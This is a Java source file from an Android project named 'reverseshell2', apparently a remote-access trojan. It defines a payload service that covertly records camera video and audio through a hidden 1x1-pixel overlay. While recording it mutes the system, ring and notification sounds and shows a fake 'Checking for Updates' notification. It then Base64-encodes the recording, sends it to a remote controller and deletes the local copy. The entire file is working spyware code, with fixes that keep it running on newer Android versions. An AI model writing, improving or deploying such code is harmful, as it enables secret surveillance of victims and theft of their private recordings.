package com.example.reverseshell2.Payloads;

import android.app.Notification;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.graphics.PixelFormat;
import android.hardware.Camera;
import android.media.AudioManager;
import android.media.CamcorderProfile;
import android.media.MediaRecorder;
import android.os.Build;
import android.os.IBinder;
import android.util.Base64;
import android.util.Log;
import android.view.Gravity;
import android.view.SurfaceHolder;
import android.view.SurfaceView;
import android.view.WindowManager;

import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;

import com.example.reverseshell2.R;
import com.example.reverseshell2.functions;
import com.example.reverseshell2.proto;

import java.io.BufferedInputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;

public class videoRecorder extends Service {

    private WindowManager windowManager;
    private SurfaceView surfaceView;
    private Camera camera = null;
    private MediaRecorder mediaRecorder = null;
    static String TAG = "videoRecoderClass";
    static final long MAX_TRANSFER = 16L * 1000 * 1000;

    File videoFile;
    private int[] savedVolumes = null;

    private static final int[] MUTED_STREAMS = {
            AudioManager.STREAM_SYSTEM, AudioManager.STREAM_MUSIC,
            AudioManager.STREAM_ALARM, AudioManager.STREAM_DTMF,
            AudioManager.STREAM_NOTIFICATION, AudioManager.STREAM_RING
    };

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // START_STICKY restarts deliver a null intent: that used to NPE here
        if (intent == null || intent.getStringExtra("ins") == null) {
            stopForeground(true);
            stopSelf();
            return START_NOT_STICKY;
        }
        String ins = intent.getStringExtra("ins");
        if (ins.equals("startFore")) {
            functions.createNotiChannel(getApplicationContext());
            startForeground(1234, buildNotification());
            String id = intent.getStringExtra("cameraid");
            try {
                startVideo(Integer.parseInt(id));
            } catch (NumberFormatException e) {
                proto.sendAsync("Failed to open camera");
                cleanup();
                stopForeground(true);
                stopSelf();
            }
        } else if (ins.equals("stopFore")) {
            startForeground(1234, buildNotification());
            videoStop();
        }
        return START_NOT_STICKY;
    }

    private Notification buildNotification() {
        return new NotificationCompat.Builder(getApplicationContext(), "channelid")
                .setContentTitle("Checking for Updates")
                .setContentText("Fetching")
                .setSmallIcon(R.drawable.ic_launcher_foreground)
                .setProgress(0, 0, true)
                .build();
    }

    public void startVideo(final int cameraID) {
        File outputDir = getApplicationContext().getCacheDir();
        try {
            videoFile = File.createTempFile("video", ".mp4", outputDir);
        } catch (IOException e) {
            e.printStackTrace();
            proto.sendAsync("Error in getting Video");
            stopForeground(true);
            stopSelf();
            return;
        }

        windowManager = (WindowManager) getSystemService(Context.WINDOW_SERVICE);
        surfaceView = new SurfaceView(getApplicationContext());
        // TYPE_TOAST windows are rejected since API 26; the overlay type is
        // the supported 1x1-preview trick on modern devices
        int windowType = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                : WindowManager.LayoutParams.TYPE_TOAST;
        final WindowManager.LayoutParams layoutParams = new WindowManager.LayoutParams(
                1, 1, windowType,
                WindowManager.LayoutParams.FLAG_WATCH_OUTSIDE_TOUCH,
                PixelFormat.TRANSLUCENT
        );
        layoutParams.gravity = Gravity.LEFT | Gravity.TOP;

        try {
            windowManager.addView(surfaceView, layoutParams);
        } catch (RuntimeException e) {
            // overlay permission missing on API 23+
            Log.d(TAG, "cannot add preview surface: " + e);
            proto.sendAsync("Failed to open camera");
            cleanup();
            stopForeground(true);
            stopSelf();
            return;
        }
        surfaceView.getHolder().addCallback(new SurfaceHolder.Callback() {
            @Override
            public void surfaceCreated(SurfaceHolder surfaceHolder) {
                muteStreams();
                try {
                    camera = Camera.open(cameraID);
                } catch (Exception e) {
                    Log.d(TAG, "Error in opening camera");
                    e.printStackTrace();
                    proto.sendAsync("Failed to open camera");
                    cleanup();
                    stopForeground(true);
                    stopSelf();
                    return;
                }

                Log.d(TAG, "camera ready");
                mediaRecorder = new MediaRecorder();
                try {
                    camera.unlock();
                    mediaRecorder.setPreviewDisplay(surfaceHolder.getSurface());
                    mediaRecorder.setCamera(camera);
                    mediaRecorder.setAudioSource(MediaRecorder.AudioSource.CAMCORDER);
                    mediaRecorder.setVideoSource(MediaRecorder.VideoSource.CAMERA);
                    mediaRecorder.setProfile(CamcorderProfile.get(CamcorderProfile.QUALITY_480P));
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                        mediaRecorder.setOutputFile(videoFile);
                    } else {
                        mediaRecorder.setOutputFile(videoFile.getAbsolutePath());
                    }
                    mediaRecorder.prepare();
                    mediaRecorder.start();
                } catch (Exception e) {
                    // prepare() errors used to be swallowed and start() crashed
                    e.printStackTrace();
                    proto.sendAsync("Error in Initialing Camera ");
                    cleanup();
                    stopForeground(true);
                    stopSelf();
                    return;
                }
                proto.sendAsync("Started Recording Video");
            }

            @Override
            public void surfaceChanged(SurfaceHolder surfaceHolder, int i, int i1, int i2) {
            }

            @Override
            public void surfaceDestroyed(SurfaceHolder surfaceHolder) {
            }
        });
    }

    public void videoStop() {
        boolean stopped = true;
        if (mediaRecorder != null) {
            try {
                mediaRecorder.stop();
            } catch (IllegalStateException e) {
                stopped = false;
                proto.sendAsync("Video Service Not Started.");
            }
            try {
                mediaRecorder.reset();
                mediaRecorder.release();
            } catch (RuntimeException e) {
                e.printStackTrace();
            }
            mediaRecorder = null;
        } else {
            stopped = false;
            proto.sendAsync("Video Service Not Started.");
        }

        if (stopped && videoFile != null && videoFile.length() != 0 && videoFile.exists()) {
            sendData(videoFile);   // worker reads, sends, then deletes the file
        } else {
            if (stopped) {
                proto.sendAsync("Error in getting Video");
            }
            if (videoFile != null) {
                videoFile.delete();
            }
        }
        cleanup();
        stopForeground(true);
        stopSelf();
    }

    /** Release camera/surface and UNMUTE the streams we silenced. */
    private void cleanup() {
        try {
            if (camera != null) {
                camera.lock();
                camera.release();
                camera = null;
            }
        } catch (RuntimeException e) {
            e.printStackTrace();
        }
        try {
            if (windowManager != null && surfaceView != null) {
                windowManager.removeView(surfaceView);
            }
        } catch (RuntimeException e) {
            e.printStackTrace();
        }
        restoreStreams();
    }

    private void muteStreams() {
        AudioManager audioManager = (AudioManager) getApplicationContext().getSystemService(Context.AUDIO_SERVICE);
        if (audioManager == null) {
            return;
        }
        savedVolumes = new int[MUTED_STREAMS.length];
        for (int i = 0; i < MUTED_STREAMS.length; i++) {
            savedVolumes[i] = audioManager.getStreamVolume(MUTED_STREAMS[i]);
            audioManager.setStreamVolume(MUTED_STREAMS[i], 0, 0);
        }
    }

    private void restoreStreams() {
        if (savedVolumes == null) {
            return;
        }
        AudioManager audioManager = (AudioManager) getApplicationContext().getSystemService(Context.AUDIO_SERVICE);
        if (audioManager != null) {
            for (int i = 0; i < MUTED_STREAMS.length; i++) {
                audioManager.setStreamVolume(MUTED_STREAMS[i], savedVolumes[i], 0);
            }
        }
        savedVolumes = null;
    }

    /** Read, encode, send, delete -- all on one worker (delete-after-read). */
    public void sendData(final File file) {
        new Thread(new Runnable() {
            @Override
            public void run() {
                if (file.length() > MAX_TRANSFER) {
                    proto.sendAsync("Video too large to transfer");
                    file.delete();
                    return;
                }
                byte[] data = new byte[(int) file.length()];
                try {
                    BufferedInputStream buf = new BufferedInputStream(new FileInputStream(file));
                    int got = 0;
                    while (got < data.length) {
                        int n = buf.read(data, got, data.length - got);
                        if (n < 0) {
                            break;
                        }
                        got += n;
                    }
                    buf.close();
                    Log.d(TAG, String.valueOf(data.length));
                    String encodedVideo = Base64.encodeToString(data, Base64.DEFAULT);
                    proto.sendAsync("stopVideo123");
                    proto.sendAsync(encodedVideo);
                } catch (Exception e) {
                    e.printStackTrace();
                    proto.sendAsync("Error in getting Video");
                } finally {
                    file.delete();
                }
            }
        }).start();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
